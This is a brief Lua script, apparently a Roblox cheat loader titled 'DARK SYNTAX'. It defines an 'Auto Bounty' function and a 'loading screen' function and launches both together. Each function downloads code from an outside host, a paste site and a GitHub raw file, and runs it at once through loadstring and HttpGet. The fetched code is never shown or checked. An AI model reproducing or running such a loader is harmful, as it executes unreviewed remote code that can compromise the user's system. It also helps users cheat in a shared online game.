-- DARK SYNTAX

-- 1. Define your Auto Bounty code
local function startAutoBounty()
    loadstring(game:HttpGet("https://paste.fe4r.click/raw/d166aaf7-3735-4b57-904f-70365a6c7627"))()
end

-- 2. Define your loading screen
local function startLoading()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/FEXXYISFLEXXING/visual/refs/heads/main/muji"))()
end

-- 3. Start both simultaneously
task.spawn(startAutoBounty)
task.spawn(startLoading)
